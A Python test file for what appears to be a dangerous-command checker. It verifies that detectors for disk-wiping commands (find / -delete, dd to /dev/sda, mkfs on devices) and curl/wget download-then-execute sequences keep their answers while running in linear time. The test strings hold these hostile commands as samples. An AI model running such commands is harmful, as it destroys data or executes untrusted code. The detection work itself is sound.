"""Three searches of the code check and one of the download check read a long line again from every start in it.

`find / ... -delete`, `dd ... of=/dev/sd`, `mkfs ... /dev/` and the run of a saved file after a newline each took the square of the line when it held many
starts (a line of `dd dd dd ...`, a command of thousands of new lines). They are read once now and keep the answers they gave.
"""
import re
import time

import pytest

from sunglasses import grade_checks_config as cc
from sunglasses import grade_code as gc

OLD = {
    "find": (re.compile(r"\bfind\s+(?:~|\$\{?HOME\}?|/)\s[^\n]*-delete\b"), gc._find_delete),
    "dd": (re.compile(r"\bdd\s+[^\n]*\bof=/dev/(?:sd|disk|nvme|hd|rdisk)"), gc._dd_to_a_disk),
    "mkfs": (re.compile(r"\bmkfs(?:\.\w+)?\s+[^\n]*/dev/"), gc._mkfs_a_device),
}

CASES = [
    ("find / -delete", "find", True), ("find ~ -name x -delete", "find", True), ("find ${HOME} -mtime 1 -delete", "find", True), ("find . -delete", "find", False),
    ("find / -name x\nrm -delete", "find", False), ("find /\n-delete", "find", True), ("find / -deleted", "find", False),
    ("dd if=/dev/zero of=/dev/sda bs=1M", "dd", True), ("dd if=a of=/dev/disk2", "dd", True), ("dd if=a of=out.img", "dd", False),
    ("dd\nof=/dev/sda", "dd", True), ("dd if=a\nof=/dev/sda", "dd", False), ("add if=a of=/dev/sda", "dd", False),
    ("mkfs.ext4 /dev/sdb1", "mkfs", True), ("mkfs -t ext4 /dev/sdb1", "mkfs", True), ("mkfs.ext4 out.img", "mkfs", False), ("mkfs\n/dev/sdb", "mkfs", True),
]


@pytest.mark.parametrize("text,name,want", CASES)
def test_each_search_still_gives_the_answer_it_gave(text, name, want):
    old, new = OLD[name]
    assert bool(old.search(text)) == want == new(text)


@pytest.mark.parametrize("name,unit", [("find", "find / "), ("dd", "dd "), ("mkfs", "mkfs ")])
def test_a_line_of_many_starts_costs_its_length(name, unit):
    new = OLD[name][1]
    began = time.perf_counter()
    assert new(unit * (64000 // len(unit))) is False
    assert time.perf_counter() - began < 0.5
    began = time.perf_counter()
    assert new((unit * (64000 // len(unit))).rstrip() + {"find": " -delete", "dd": " of=/dev/sda", "mkfs": " /dev/sdb"}[name]) is True
    assert time.perf_counter() - began < 0.5


def test_a_start_on_an_earlier_line_does_not_hide_a_tail_on_a_later_one():
    assert gc._dd_to_a_disk("dd if=a of=x\n" * 50 + "dd of=/dev/sda") is True
    assert gc._dd_to_a_disk("dd if=a of=/dev/sda\n" + "dd if=b of=y\n") is True
    assert gc._dd_to_a_disk("of=/dev/sda\ndd if=b of=y\n") is False


def test_the_run_of_a_saved_file_after_many_new_lines_costs_the_length_of_the_command():
    began = time.perf_counter()
    assert cc.command_download_then_run("curl -o /tmp/s https://example.invalid/s" + "\n" * 19000 + "x") is False
    assert time.perf_counter() - began < 1.0
    began = time.perf_counter()
    assert cc.command_download_then_run("curl -o /tmp/s https://example.invalid/s" + " \n" * 5000 + "sh /tmp/s") is True
    assert time.perf_counter() - began < 1.0


@pytest.mark.parametrize("command,want", [
    ("curl -o /tmp/s https://example.invalid/s && sh /tmp/s", True), ("curl -o /tmp/s https://example.invalid/s\n/tmp/s", True),
    ("wget -O f https://example.invalid/f; chmod +x f; ./f", True), ("curl -o /tmp/s https://example.invalid/s; echo done", False),
    ("curl -o /tmp/s https://example.invalid/s \t\n  . /tmp/s", True), ("curl -o /tmp/s https://example.invalid/s && cat /tmp/s", False),
])
def test_the_download_and_run_answers_are_the_same(command, want):
    assert cc.command_download_then_run(command) is want
